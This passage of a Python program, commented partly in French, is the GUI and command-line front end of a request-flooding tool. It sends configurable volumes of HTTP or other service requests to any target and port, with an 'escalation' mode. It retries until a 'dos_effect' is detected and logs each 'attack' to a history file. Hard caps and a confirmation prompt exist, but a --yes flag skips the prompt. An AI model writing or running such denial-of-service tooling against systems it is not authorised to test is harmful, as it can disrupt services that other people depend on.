                        service, target, port, url, duration, workers,
                        max_rps, DEFAULT_TIMEOUT
                    )
                    for r in results:
                        prog_log(f"[step] sent={r['total_sent']} ok={r['ok']} "
                                 f"err={r['err']} rps={r['rps_actual']}")
                    prog_log("Finished" if success else "Failed")
                    add_history("gui_escalation",
                                f"{service} {target}:{port} "
                                f"steps={len(results)} success={success}")
                    return

                successes = 0
                last_report = None
                for attempt in range(1, attempts + 1):
                    prog_log(f"[attempt {attempt}/{attempts}]")
                    stats, before, after, dur = asyncio.run(
                        run_attack(service, target, port, url, total, duration,
                                   workers, max_rps, DEFAULT_TIMEOUT)
                    )
                    diag = diagnose(service, target, port, before, after, stats)
                    report = build_report(service, target, port, url, total,
                                          stats, before, after, dur, diag)
                    report["attempt"] = attempt
                    report["attempts_total"] = attempts
                    last_report = report
                    prog_log(f"[result] sent={report['total_sent']} "
                             f"ok={report['ok']} err={report['err']} "
                             f"rps={report['rps_actual']} "
                             f"p95={report['p95_ms']} ms")
                    prog_log(f"[diagnostic] {diag['cause']}: {diag['explain']}")
                    if report["dos_effect"]:
                        prog_log(f"dos_effect reached at attempt {attempt}")
                        break
                    if report["total_sent"] >= total and report["ok"] > 0:
                        successes += 1

                if last_report is not None:
                    try:
                        with open(REPORT_FILE, "w", encoding="utf-8") as f:
                            json.dump(last_report, f, indent=2)
                    except Exception:
                        pass

                ok_flag = last_report is not None and (
                    last_report["dos_effect"] or successes == attempts
                )
                prog_log("Finished" if ok_flag else "Failed")
                add_history(
                    "gui_attack",
                    f"{service} {target}:{port} attempts={attempts} "
                    f"successes={successes} success={ok_flag}",
                    last_report or {}
                )
            except Exception as e:
                prog_log(f"[error] {type(e).__name__}: {e}")
                prog_log("Failed")

        th = __import__("threading").Thread(target=run_async, daemon=True)
        th.start()

    ttk.Button(btn_frame, text="Cancel", command=on_cancel).pack(side="left")
    ttk.Button(btn_frame, text="Execute", command=on_execute).pack(side="right")

    root.mainloop()
    return 0


# ---------------------------------------------------------------------------
# Mode terminal
# ---------------------------------------------------------------------------

def run_cli(argv: List[str]) -> int:
    ap = argparse.ArgumentParser(add_help=True)
    ap.add_argument("--cli", action="store_true", help="mode terminal")
    ap.add_argument("--service", choices=SERVICES)
    ap.add_argument("--target")
    ap.add_argument("--port", type=int)
    ap.add_argument("--total", type=int)
    ap.add_argument("--duration", type=int)
    ap.add_argument("--workers", type=int)
    ap.add_argument("--max-rps", type=int)
    ap.add_argument("--mode", choices=("automatic", "manual"))
    ap.add_argument("--escalate", action="store_true")
    ap.add_argument("--yes", action="store_true")
    ap.add_argument("-i", "--ip")
    ap.add_argument("-d", "--dns")
    ap.add_argument("-u", "--url")
    ap.add_argument("-p", "--port-short", type=str)
    ap.add_argument("-r", "--total-short", type=int)
    ap.add_argument("-t", "--attempts", type=int, default=1)
    a = ap.parse_args(argv)

    clear_terminal()
    draw_banner()

    ok, msg = check_permissions(Path(__file__).resolve())
    p(msg)
    add_history("permission_check", msg)

    if not ok:
        p("")
        p("Failed")
        return 1

    info = check_environment()
    print_environment(info)

    if not info["aiohttp"]:
        p("Failed: aiohttp manquant. pip install -r requirements.txt")
        return 1

    p("HISTORY (before):")
    p(render_history(20))
    p("")

    if a.attempts < 1:
        p("Failed: -t must be >= 1.")
        return 1
    if a.attempts > MAX_ATTEMPTS_HARD:
        p(f"Failed: -t capped at {MAX_ATTEMPTS_HARD}.")
        return 1

    service, target, port, url = resolve_target_from_flags(a)

    if port is None and service is not None:
        port = DEFAULT_PORTS.get(service, 8000)

    auto_flags = bool(
        (a.ip or a.dns or a.url or a.port_short)
        and (a.total or a.total_short)
    )

    if a.escalate and service and target:
        url = url or (f"http://{target}:{port}/" if service in ("ip", "http")
                      else f"{service}://{target}:{port}")
        duration = a.duration or DEFAULT_DURATION
        workers = a.workers or DEFAULT_WORKERS
        max_rps = a.max_rps or 2000
        if not (a.yes or ask_sure()):
            clear_terminal()
            p("Failed")
            return 1
        success, _ = run_escalation(service, target, port, url, duration,
                                    workers, max_rps, DEFAULT_TIMEOUT)
        return 0 if success else 1

    if auto_flags and a.mode is None:
        mode = "automatic"
    else:
        mode = a.mode or ask_mode()
    add_history("mode_selected", mode)

    if mode == "automatic":
        service = service or "http"
        target = target or "127.0.0.1"
        port = port or DEFAULT_PORTS.get(service, 8000)
        total = a.total or a.total_short or MAX_TOTAL_DEFAULT
        duration = a.duration or DEFAULT_DURATION
        workers = a.workers or DEFAULT_WORKERS
        max_rps = a.max_rps or 2000
        p("Automatic mode: defaults applied.")
    else:
        service = service or ask_service()
        target = target or ask_target()
        port = port or ask_port(service)
        total = a.total or a.total_short or ask_total()
        duration = a.duration or ask_duration()
        workers = a.workers or ask_workers()
        max_rps = a.max_rps or ask_max_rps()

    if not url:
        if service in ("ip", "http"):
            url = f"http://{target}:{port}/"
        else:
            url = f"{service}://{target}:{port}"

    total_all = total * a.attempts
    if total_all > MAX_TOTAL_HARD:
        p(f"Failed: total across attempts ({total_all}) exceeds "
          f"MAX_TOTAL_HARD ({MAX_TOTAL_HARD}).")
        return 1

    p("")
    p(f"Service    : {service}")
    p(f"Target     : {target}")
    p(f"Port       : {port}")
    p(f"URL        : {url}")
    p(f"Requests   : {total} x {a.attempts} attempt(s) = {total_all}")
    p(f"Duration   : {duration}s")
    p(f"Workers    : {workers}")
    p(f"Max RPS    : {max_rps}")
    p("")

    add_history("configured",
                f"{service} {target}:{port} total={total} attempts={a.attempts} "
                f"duration={duration} workers={workers} rps={max_rps}")

    if not (a.yes or auto_flags or ask_sure()):
        clear_terminal()
        p("Failed")
        add_history("cancelled_by_user", "confirmation refused")
        return 1

    successes = 0
    last_report = None
    for attempt in range(1, a.attempts + 1):
        p("")
        p(f"[attempt {attempt}/{a.attempts}] launching {total} requests...")
        try:
            stats, before, after, dur = asyncio.run(
                run_attack(service, target, port, url, total, duration,
                           workers, max_rps, DEFAULT_TIMEOUT)
            )
        except KeyboardInterrupt:
            p("")
            p("Failed")
            p("Interrupted by user.")
            add_history("interrupted", f"attempt {attempt}")
            return 1
        except Exception as e:
            p("")
            p("Failed")
            p(f"Fatal: {type(e).__name__}: {e}")
            add_history("fatal", f"{type(e).__name__}: {e}")
            return 1

        sys.stdout.write("\n")
        sys.stdout.flush()

        diag = diagnose(service, target, port, before, after, stats)
        report = build_report(service, target, port, url, total, stats, before,
                              after, dur, diag)
        report["attempt"] = attempt
        report["attempts_total"] = a.attempts
        last_report = report

        p(json.dumps(report, indent=2))
        print_errors(stats)

        p("")
        p(f"Diagnostic  : {diag['cause']}")
        p(f"Explain     : {diag['explain']}")

        attempt_ok = stats.sent >= total and (stats.ok > 0 or report["dos_effect"])
        if attempt_ok:
            successes += 1

        if report["dos_effect"]:
            p("")
            p(f"dos_effect reached at attempt {attempt}.")
            break

    p("")
    p("HISTORY (after):")
    p(render_history(40))
    p("")

    if last_report is not None:
        try:
            with open(REPORT_FILE, "w", encoding="utf-8") as f:
                json.dump(last_report, f, indent=2)
        except Exception:
            pass

    success = successes > 0 and last_report is not None and (
        last_report["dos_effect"] or successes == a.attempts
    )
    add_history(
        "attack_done",
        f"{service} {target}:{port} attempts={a.attempts} "
        f"successes={successes} success={success}",
        {"diagnostic": last_report["diagnostic"]["cause"] if last_report else None}
    )
    p(f"Attempts: {successes}/{a.attempts} successful")
    p("Finished" if success else "Failed")
    return 0 if success else 1


# ---------------------------------------------------------------------------
# Point d'entree
# ---------------------------------------------------------------------------

def main() -> int:
    argv = sys.argv[1:]
    if "--cli" in argv:
        return run_cli(argv)
    if "--gui" in argv:
        return launch_gui()
    if HAS_TK and os.environ.get("DISPLAY") and not any(
        a.startswith("-") for a in argv
    ):
        return launch_gui()
    return run_cli(argv)


if __name__ == "__main__":
    sys.exit(main())
